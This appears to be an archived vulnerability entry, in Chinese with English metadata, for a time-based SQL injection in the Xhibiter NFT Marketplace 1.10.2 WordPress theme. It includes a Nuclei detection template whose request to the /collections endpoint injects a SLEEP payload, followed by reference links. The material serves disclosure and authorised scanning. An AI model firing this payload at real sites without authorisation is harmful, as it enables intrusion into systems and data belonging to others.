---
title: 'xhibiter-nft-sqli: Xhibiter NFT Marketplace 1.10.2 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Xhibiter NFT Marketplace
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/xhibiter-nft-sqli.yaml
biupoc_url: https://poc.biu.life/ti/XPs9j7bOx5FTaZwlus1SC5URrFlhKEutTbhLGAyXCq_yltefhmliG-eBPjX-nsdflCTuHupPkTKUH7CHCFltlCbuFEJWAY8DzSgTNIq0V1kwpyiESw
references:
- https://www.exploit-db.com/exploits/52060
- https://www.vulncheck.com/advisories/xhibiter-nft-marketplace-sql-injection-via-collections-endpoint
- https://github.com/advisories/GHSA-ph78-v3h9-v4v9
- https://pentest-tools.com/vulnerabilities-exploits/xhibiter-nft-marketplace-1102-sql-injection_26057
- https://cvefeed.io/vuln/detail/CVE-2024-58290
- https://nvd.nist.gov/vuln/detail/CVE-2024-58290
- https://blog.securelayer7.net/sql-injection-vulnerability-in-xhibiter-nft-marketplace/
- https://github.com/SohelYousef/CVE-2024-58290-Xhibiter-SQLi
- https://www.cvedetails.com/cve/CVE-2024-58290/
- https://s4e.io/tools/xhibiter-nft-marketplace-sqli
---

# xhibiter-nft-sqli: Xhibiter NFT Marketplace 1.10.2 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XPs9j7bOx5FTaZwlus1SC5URrFlhKEutTbhLGAyXCq_yltefhmliG-eBPjX-nsdflCTuHupPkTKUH7CHCFltlCbuFEJWAY8DzSgTNIq0V1kwpyiESw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Xhibiter NFT Marketplace
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Xhibiter NFT Marketplace version 1.10.2 is vulnerable to a SQL Injection vulnerability. This allows an attacker to manipulate SQL queries by injecting malicious SQL code through vulnerable input fields.

## PoC

```yaml
id: xhibiter-nft-sqli

info:
  name: Xhibiter NFT Marketplace 1.10.2 - SQL Injection
  author: ProjectDiscoveryAI
  severity: high
  description: |
    The Xhibiter NFT Marketplace version 1.10.2 is vulnerable to a SQL Injection vulnerability. This allows an attacker to manipulate SQL queries by injecting malicious SQL code through vulnerable input fields.
  reference:
    - https://www.exploit-db.com/exploits/52060
    - https://blog.securelayer7.net/sql-injection-vulnerability-in-xhibiter-nft-marketplace/
    - https://x.com/ExploitDB/status/1807782485549560196
  classification:
    cwe-id: CWE-89
  metadata:
    publicwww-query: "/wp-content/themes/xhibiter/"
    max-request: 2
  tags: xhibiter,sqli,time-based-sqli,wordpress,wp-theme,nft,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        part: body
        words:
          - '/wp-content/themes/xhibiter/'
        internal: true

  - raw:
      - |
        GET /collections?id=2'+AND+(SELECT+1492+FROM+(SELECT(SLEEP(7)))HsLV)+AND+'KEOa'='KEOa HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'duration>=7'
        condition: and
# digest: 4b0a00483046022100f595a7989b74362bf06a43542dfa77339f89cdb9c7da1124355dd156017afe27022100915d1e34baa92f8fee62851836e93da833b2008d791c7f1454b23b7559591b16:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_xhibiter-nft-sqli-xhibiter-nft-marketplace-1-10-2-sql-injection.yaml`](../../pocs/2025/2025_xhibiter-nft-sqli-xhibiter-nft-marketplace-1-10-2-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/xhibiter-nft-sqli.yaml
- https://www.exploit-db.com/exploits/52060
- https://www.vulncheck.com/advisories/xhibiter-nft-marketplace-sql-injection-via-collections-endpoint
- https://github.com/advisories/GHSA-ph78-v3h9-v4v9
- https://pentest-tools.com/vulnerabilities-exploits/xhibiter-nft-marketplace-1102-sql-injection_26057
- https://cvefeed.io/vuln/detail/CVE-2024-58290
- https://nvd.nist.gov/vuln/detail/CVE-2024-58290
- https://blog.securelayer7.net/sql-injection-vulnerability-in-xhibiter-nft-marketplace/
- https://github.com/SohelYousef/CVE-2024-58290-Xhibiter-SQLi
- https://www.cvedetails.com/cve/CVE-2024-58290/
- https://s4e.io/tools/xhibiter-nft-marketplace-sqli
